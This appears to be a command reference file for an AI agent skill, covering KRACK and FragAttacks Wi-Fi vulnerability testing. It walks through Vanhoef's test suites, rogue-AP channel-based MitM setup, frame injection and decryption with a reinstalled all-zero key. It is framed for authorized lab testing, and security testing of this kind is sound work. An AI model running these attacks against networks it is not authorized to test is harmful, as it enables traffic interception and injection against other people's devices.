# KRACK & FragAttacks Command Arsenal — `godmode-krack-fragattacks`

Exhaustive, copy-paste command set for key-reinstallation (KRACK) and frame fragmentation/aggregation (FragAttacks) testing. Authorized/owned-lab targets only — these run a rogue AP, force reconnects, and inject on licensed Wi-Fi channels. `SKILL.md` holds the curated subset, the CVE map, and the decision flow — this file is the long tail. Vanhoef's suites are the ground truth; flag names drift between commits, so always confirm with `--help` and the repo README.

Legend: `wlan0` = attacker test radio, `wlan1`/`wlan2` = second monitor/AP radios, `<AP>` = target BSSID, `<CH>` = channel, `<CLIENT>` = victim STA MAC.

---

## 0. Rig: hardware, drivers, isolation

KRACK/FragAttacks are exquisitely sensitive to the radio. A card that silently reorders or drops injected frames produces **false negatives** — "not vulnerable" when the target actually is. Use the author-recommended chipsets and validate with the suite's own sanity test before trusting any verdict.

| Role | Recommended chipset | Driver | Why |
|---|---|---|---|
| Attacker AP / rogue | Atheros AR9271 (2.4), ath9k/ath10k, mt76 | `ath9k_htc`, `ath10k`, `mt76` | reliable injection + AP mode; Vanhoef's `hostap` fork patched for these drivers |
| Second monitor | same family | same | channel-based MitM needs a 2nd radio on the real channel |
| Client-under-test | the real target | its own | patch state is per-supplicant/driver — test the actual device |

```bash
# confirm the driver supports AP + monitor + injection
iw list | grep -A12 "Supported interface modes"     # need: AP, monitor
sudo airmon-ng                                        # PHY/iface/driver/chipset
# disable power save and hardware offloads that corrupt injection timing
sudo iw dev wlan0 set power_save off
# isolate: do this in an RF-shielded box or a quiet lab; CSA + forced reconnects are loud
sudo iw reg set <CC>                                  # regulatory domain of the TEST SITE
```

## 1. Capability recon (what handshakes/features expose which CVE)

```bash
# cipher + PMF + 11r/TDLS/WNM from beacons & assoc
sudo airodump-ng --band abg -w recon wlan0mon
sudo tshark -i wlan0mon -Y 'wlan.fc.type_subtype==0x08' \
  -T fields -e wlan.ssid -e wlan.rsn.akms \
  -e wlan.rsn.capabilities.mfpc -e wlan.rsn.capabilities.mfpr \
  -e wlan.rsn.capabilities.ptksa_replay_counter
# 802.11r (FT) present?  -> CVE-2017-13082 (the most reliable KRACK variant, no disconnect needed)
sudo tshark -i wlan0mon -Y 'wlan.tag.number==55'        # Mobility Domain element = FT enabled
# TKIP negotiated?  -> GCMP/TKIP keystream-reuse decryption is far worse than CCMP (replay only)
sudo tshark -i wlan0mon -Y 'wlan.rsn.pcs.type==2'       # 2 = TKIP
```

Reading it: **PMF required** does NOT stop KRACK/FragAttacks (it protects management frames, not key install or fragment reassembly) but it blocks spoofed deauth, so plan the MitM around CSA rather than eviction. **FT/11r** → prioritise `krack-ft-test.py`. **TKIP/GCMP** → keystream reuse enables forging; **CCMP** → mostly replay + one-directional decrypt.

## 2. KRACK — key-reinstallation test suite

```bash
git clone https://github.com/vanhoefm/krackattacks-scripts
cd krackattacks-scripts/krackattack
sudo ./disable-hwcrypto.sh            # REQUIRED on some drivers so the test AP sees raw frames
./krack-test-client.py                # all 4-way variants; connect target to printed SSID
./krack-test-client.py --tptk         # install a temporary PTK first (variant that defeats some fixes)
./krack-test-client.py --tptk-rand    # randomised TPTK variant
./krack-test-client.py --group        # group-key handshake reinstallation (CVE-2017-13080/13081)
./krack-test-client.py --gtkinit      # GTK reinstall during initial handshake
./krack-ft-test.py                    # 802.11r Fast BSS Transition (CVE-2017-13082) — AP-side
```

Verdict strings: `"IV reuse detected (IV=...)! Client is vulnerable to (part of) the KRACK attack"` or, worst case on `wpa_supplicant` 2.4–2.6 / Android 6, `"all-zero encryption key (TK) installed"` — the client reinstalled an **all-zero TK**, so traffic is decryptable with a known key. `"Client DOESN'T reinstall..."` = that handshake variant is patched (test the others before concluding patched).

```bash
# all-zero-TK confirmation (Android 6 / wpa_supplicant 2.4-2.6): decrypt with the zero key
# capture the post-reinstall data frames, then in Wireshark set the PTK/TK to all-zero.
```

## 3. FragAttacks — fragmentation/aggregation test suite

```bash
git clone https://github.com/vanhoefm/fragattacks
cd fragattacks && ./build.sh                 # builds the patched hostap (needs libnl, openssl dev)
sudo ./pyenv/bin/python fragattacks.py wlan0 ping    # SANITY: client must connect + get reply

# --- design flaws (present even in correct implementations) ---
sudo ... fragattacks.py wlan0 ping I,E,E              # baseline fragmented, encrypted
sudo ... fragattacks.py wlan0 ping-frag-sep          # fragments sent in separate frames
sudo ... fragattacks.py wlan0 mixed-key              # CVE-2020-24587 reassemble across rekey
sudo ... fragattacks.py wlan0 cache-poison           # CVE-2020-24586 fragment cache not cleared
sudo ... fragattacks.py wlan0 ping I,E,E --amsdu     # CVE-2020-24588 A-MSDU aggregation
sudo ... fragattacks.py wlan0 amsdu-inject           # craft payload parsed as A-MSDU subframe

# --- implementation flaws (test FIRST; most devastating & common on IoT/embedded) ---
sudo ... fragattacks.py wlan0 ping I,P,P             # accept plaintext fragment? (26140/26143)
sudo ... fragattacks.py wlan0 ping I,P --bcast-ra    # plaintext broadcast fragment (26145)
sudo ... fragattacks.py wlan0 eapol-amsdu            # plaintext A-MSDU w/ RFC1042/EAPOL (26144)
sudo ... fragattacks.py wlan0 eapol-inject           # forward EAPOL from unauthenticated (26139)
sudo ... fragattacks.py wlan0 ping I,E,E,E --pn-per-qos  # non-consecutive PN reassembly (26146)

# run AGAINST an AP instead of a client:
sudo ... fragattacks.py wlan0 ping I,E,E --ap <AP-SSID>
```

Verdict: `">>> FragAttack.received ping"` (or the test's success line) means the injection/reassembly path was accepted → **vulnerable** to that CVE. Record which test passed; each maps to a specific CVE row in `SKILL.md`.

## 4. Channel-based MitM (the enabler for live exploitation)

```bash
# Both families need a MitM that can withhold/delay/forward frames WITHOUT breaking encryption.
# Clone the real AP on a DIFFERENT channel and lure the client with a CSA beacon:
cd krackattacks-scripts/krackattack
sudo ./krack-test-client.py            # the script builds the channel-based MitM internally
# conceptual manual form (hostapd rogue on CH_B, real AP on CH_A, CSA to move the client):
#   rogue AP: same SSID + BSSID, channel CH_B
#   relay encrypted frames A<->B, choosing when to drop the client's handshake ACK so the AP
#   retransmits message 3 -> client reinstalls PTK at the chosen moment.
```

## 5. Proving impact (safe PoC) + capture

```bash
# nonce/IV reuse evidence: two encrypted frames sharing a PN after a forced reinstall
sudo tshark -i wlan0mon -Y "wlan.ccmp.extiv" -T fields -e wlan.sa -e wlan.ccmp.extiv | sort | uniq -d
# FragAttacks: the suite's own "received ping" line is the definitive, non-destructive proof.
# Injection PoC: inject ONE uniquely-tagged ICMP echo to a host YOU control; show it arrive.
#   Never inject into live client sessions or alter real traffic.
```

## 6. Patch-state verification (do NOT infer from OS version)

```bash
# wpa_supplicant / hostapd version on a Linux target (KRACK fixed broadly in 2.7; 2.6 vulnerable)
wpa_supplicant -v ; hostapd -v
# Linux kernel mac80211 FragAttacks fixes landed 2021-05 (5.12.x+ backports): check distro errata
# Embedded/IoT: there is no shortcut — read the vendor firmware advisory per CVE.
```

Known fix landmarks (verify per device against the vendor advisory before writing "patched"):

| Stack | KRACK (2017) | FragAttacks (2021) |
|---|---|---|
| `wpa_supplicant`/`hostapd` | fixed 2.7 (2.6 vuln; 2.4–2.6 all-zero-TK) | patches 2021-05 (w1.fi/security/2020-1) |
| Linux kernel `mac80211` | n/a (supplicant) | fixes merged ~5.12, backported to LTS 2021-05 |
| Android | patched Dec 2017 bulletin onward | Android Security Bulletin 2021 onward |
| Windows / Apple | 2017 Oct/Nov updates | 2021 platform updates |
| Embedded Wi-Fi (RTOS/IoT) | frequently **unpatched** | frequently **unpatched** — test the impl bugs first |

---

## Tool index

- krackattacks-scripts — https://github.com/vanhoefm/krackattacks-scripts
- fragattacks — https://github.com/vanhoefm/fragattacks
- hostap (upstream, for version/advisory) — https://w1.fi/
- aircrack-ng (recon/injection test) — https://www.aircrack-ng.org/
- Wireshark/tshark (frame analysis, decrypt with recovered keys) — https://www.wireshark.org/
